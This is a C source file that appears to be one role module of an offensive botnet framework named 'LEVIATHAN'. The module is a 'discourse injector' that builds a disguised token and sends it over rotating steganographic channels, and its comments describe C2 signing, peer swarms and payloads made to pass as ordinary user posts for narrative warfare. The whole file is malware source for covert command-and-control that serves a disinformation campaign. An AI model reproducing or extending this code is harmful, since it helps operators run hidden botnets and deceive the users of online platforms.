/*
 * LEVIATHAN — DISCOURSE INJECTOR (Tier 9, Memetic)
 * Pulls the current narrative frame (selected by narrative_warfare)
 * and emits a small "discourse injection" payload via the stego
 * channels. The payload shape mimics benign user-generated content
 * (status update, comment, microblog post) so it blends with the
 * target platform's noise floor.
 *
 * Payloads are deterministic, hash-derived, and signed at the C2 layer
 * so peer swarms can verify authenticity without us leaking the frame
 * string itself.
 */

#include "../include/roles.h"

void lv_role_discourse_injector(void) {
    /* Synthesize a 64-byte "discourse" token seeded by node_id, the
     * current threat level, and the RDTSC. */
    u64 tsc = __rdtsc();
    u32 seed = g_state.node_id ^ (u32)tsc ^ (u32)(g_state.threat_level * 256.0f);

    u8 token[64];
    u32 p = 0;
    *(u32 *)(token + p) = 0x44494E4A;       /* "DINJ" */
    p += 4;
    *(u32 *)(token + p) = seed;             p += 4;
    *(u64 *)(token + p) = GetTickCount64(); p += 8;

    /* Pad with hash-shaped bytes so the result looks like a content ID. */
    u8 fill[SHA3_512_BYTES];
    sha3_512(token, p, fill);
    if (sizeof(token) - p >= 16) {
        memcpy(token + p, fill, 16);
        p += 16;
    }

    /* Spread across the rotating stego channel by minute. */
    int chan = (int)((GetTickCount64() / 60000) % 6);
    lv_stego_send(token, p, chan);
}
